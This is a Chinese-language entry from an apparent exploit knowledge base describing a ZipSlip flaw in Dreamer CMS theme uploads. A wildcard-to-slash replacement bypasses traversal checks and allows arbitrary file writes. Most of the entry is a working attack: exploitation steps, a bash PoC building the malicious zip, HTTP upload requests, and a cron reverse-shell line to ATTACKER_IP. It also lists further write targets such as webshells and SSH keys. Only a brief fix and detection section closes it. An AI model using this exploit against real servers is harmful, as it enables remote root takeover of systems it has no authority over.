---
id: web-generic-file-upload-dreamer-cms-theme-zip-wildcard-slash-traversal-rce
title: Dreamer CMS 主题包 ZipSlip：条目名 * 被替换为 / 绕过穿越检查，任意文件写并写 cron 反弹 Shell
type: scenario
domain: web
path: web/generic/file-upload
technique: dreamer-cms-zip-wildcard-slash-slip
tags:
- java
- file-upload
- zip
- zip-slip
- path-traversal
- dreamer-cms
- cron
- rce
- replaceall
- wildcard
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1069
  verified_at: '2026-12-11T15:17:04+08:00'
  notes: 已对照原文与10张截图核对：ZipUtils.unZipFiles的(descDir+zipEntryName).replaceAll("\*","/")、descDir-templates/、zipEntryName=..*..*a、outPath=D:\dreamer-cms\templates/../../a、D:\a落盘与40004报错均在解压之后、Linux写/var/spool/cron/root后nc收到root shell，均与正文一致。验证中修正三处：类名ThemeController→ThemesController（图07调试器）；PoC穿越段由错误的.*序列改为..*序列（.*仅产生./不产生../，原PoC到不了/var/spool/cron/root）；『穿越检查发生在替换之前』改为『任何替换前基于字面../的检查都会被绕过且写盘前无规范化校验』（原文正文未见前置检查代码）。未填affected_versions正确（原文未声明产品版本）。无来源/URL泄漏
url: /docs/web/generic/file-upload/web-generic-file-upload-dreamer-cms-theme-zip-wildcard-slash-traversal-rce/
draft: false
kb_aliases:
- Dreamer CMS 主题上传 getshell
- ZipUtils.unZipFiles 目录穿越
- 星号替换斜杠绕过
- replaceAll("*","/") 穿越
- zip 条目名注入 cron
- 主题包 zip slip
---

## 一句话结论

Dreamer CMS 后台主题管理上传 zip 后，`ZipUtils.unZipFiles` 把 zip 条目名拼进模板目录再执行 `.replaceAll("\\*", "/")`；条目名用字面 `*` 代替 `/` 书写（如 `..*..*a` 替换后就是 `../../a`），任何在替换前基于原始条目名做字面 `../` 检查的防护都会被绕过，且写盘前没有规范化/前缀校验，从而实现任意文件写；Linux 下把文件名构造成替换后指向 `/var/spool/cron/root` 的路径并写入反弹 shell 定时任务，即可在 Web 进程权限（原文实测 root）下 getshell。

## 原理

- 入口：`ThemesController.add(String themePath)`（`/admin/theme/add`，`@RequiresPermissions` 限定主题管理）先拼出上传 zip 路径，再执行 `String targetDir = rootPath + "templates/"; theme = ZipUtils.unZipFiles(zipFile, targetDir);`。
- 解压函数关键行：`String outPath = (descDir + zipEntryName).replaceAll("\\*", "/");`，随后按 `outPath` 建目录并用 `new FileOutputStream(outPath)` 写入。`replaceAll("*","/")` 本是用来兼容路径分隔符被压成 `*` 的 zip（部分 Windows 打包工具），但它发生在拼接之后、写入之前，且之后没有 `getCanonicalPath()`/`normalize()` 与目标目录前缀校验。
- 绕过逻辑：安全检查看到的条目名里没有字面的 `../` 或路径分隔符，只有 `*`；替换发生后才出现 `/` 与 `..`。条目名 `..*..*a` 拼接 `.../templates/` 后变成 `.../templates/../../a`，文件被写到模板目录两级之外（原文在 Windows 上写到 `D:\a`）。
- Linux 下升级为 RCE：cron 的任务文件位于 `/var/spool/cron/`（root 为 `/var/spool/cron/root`，Debian 系为 `/var/spool/cron/crontabs/root`）。把条目名构造成一串 `..*` 段（段数按目标目录深度决定）再接 `var*spool*cron*root`，替换后就是相对 `templates/` 指向 crontab 文件的路径；写入内容为一分钟一次的反弹 shell 任务。
- 为什么成立：目录穿越的防护若只检查替换前的原始字符串，等价于没有防护；最终写文件路径才是安全边界。cron 会按 crontab 文件属主执行任务，Web 进程以 root 运行时即获得 root 权限。

## 触发条件

- 目标为 Dreamer CMS（`cc.iteachyou.cms`）且启用主题上传，攻击者持有具备主题管理权限的后台会话。
- `ZipUtils.unZipFiles` 保留 `replaceAll("\\*", "/")` 且没有对最终路径做规范化/前缀校验。
- Web 进程对模板目录之外的路径有写权限（决定可写位置；cron 路径在多数发行版需 root 或宽松权限）。
- 系统启用 cron 且目标任务目录可写；否则可改用其他任意写目标（JSP webshell、authorized_keys、cron.d、systemd 等）。

## 利用步骤

1. 登录后台进入主题管理，确认上传接口（`/upload/uploadFile`）与添加主题接口（`POST /admin/theme/add`，参数 `themePath`）可用。
2. 验证穿越：Linux 上 `touch '..*..*a'; zip -r a.zip '..*..*a'`；上传得到 themePath 后调用 add，观察在模板目录两级之外生成文件 `a`。
3. 构造 cron 条目名：用一串 `..*` 段拼出足够多的 `../`（段数按目标目录深度决定），再接 `var*spool*cron*root`，使替换后从 `templates/` 指向 `/var/spool/cron/root`；文件内容为反弹 shell 定时任务：
   `*/1 * * * * bash -i >& /dev/tcp/ATTACKER_IP/2333 0>&1`
4. 打包上传并调用 add；接口会因缺少 theme.json 返回 40004/报错，但解压写出在报错之前已完成。
5. 攻击端监听端口，等待 cron 在下一分钟执行任务，收到 Web 用户（原文为 root）的 Shell。

## PoC

```bash
# 1) 生成恶意条目名（Linux，* 为字面星号）
#    替换后相对 templates/ 的目标：../../../../.../var/spool/cron/root
NAME='..*..*..*..*..*..*..*..*..*..*..*..*..*..*..*..*var*spool*cron*root'
echo '*/1 * * * * bash -i >& /dev/tcp/ATTACKER_IP/2333 0>&1' > "$NAME"
zip -r poc.zip "$NAME"
```

```http
POST /upload/uploadFile HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="file"; filename="poc.zip"
Content-Type: application/x-zip-compressed

PK...
------Boundary--
```

```http
POST /admin/theme/add HTTP/1.1
Host: target
Cookie: <管理员会话>
Content-Type: application/x-www-form-urlencoded

themePath=20250225%2F<hash>.zip&file=
```

```text
预期：add 返回「主题包中不包含 theme.json 描述文件」错误（40004），但
/var/spool/cron/root 已被写入；一分钟后攻击端监听到反弹 Shell。
```

## 变体与关联

- 变体（穿越段构造）：`..*..*` 直接两级；`..*` 段数量可按目标目录深度调整，或针对 Windows 用 `..*..*` 写到任意盘符路径。
- 变体（任意写目标）：模板目录覆盖主题文件（模板注入）、写 JSP/静态资源到 Web 根、写 `~/.ssh/authorized_keys`、`/etc/cron.d/`、systemd unit、profile 脚本。
- 关联：[[web-generic-file-upload-ant-zipslip-leading-dotdot-prefix-bypass]]（`startsWith('../')` 检查被 `./../../` 绕过的同类 zip-slip）、[[web-generic-file-upload-crond-path-traversal-rce]]（路径穿越写 cron 的通用利用）、[[web-generic-file-upload-esafenet-hiddenwatermark-zipslip-webshell]]（zip-slip 写 webshell）。
- 边界：需要后台主题管理权限；若解压库在替换后做 canonical path 前缀校验、或移除 `*`→`/` 替换则失效；cron 方案依赖目标能写 crontab 且 cron 运行。

## 检测与防御

- 修复：解压前拒绝条目名中的 `..` 与异常分隔符；拼接后取 `getCanonicalPath()` 并校验 `startsWith(new File(descDir).getCanonicalPath() + File.separator)`；不要使用 `replaceAll("*","/")` 这类后置变换；改用带 zip-slip 防护的库（如 zip4j）。
- 加固：Web 进程降权（禁止 root 运行），模板与上传目录独立分区并限制写权限；crontab 目录仅 root 可写。
- 检测：上传的 zip 条目名含 `*`、`..` 或路径异常；主题添加后模板目录外出现新文件；`/var/spool/cron` 文件被非 cron 程序修改；Web 进程发起对外反弹连接。
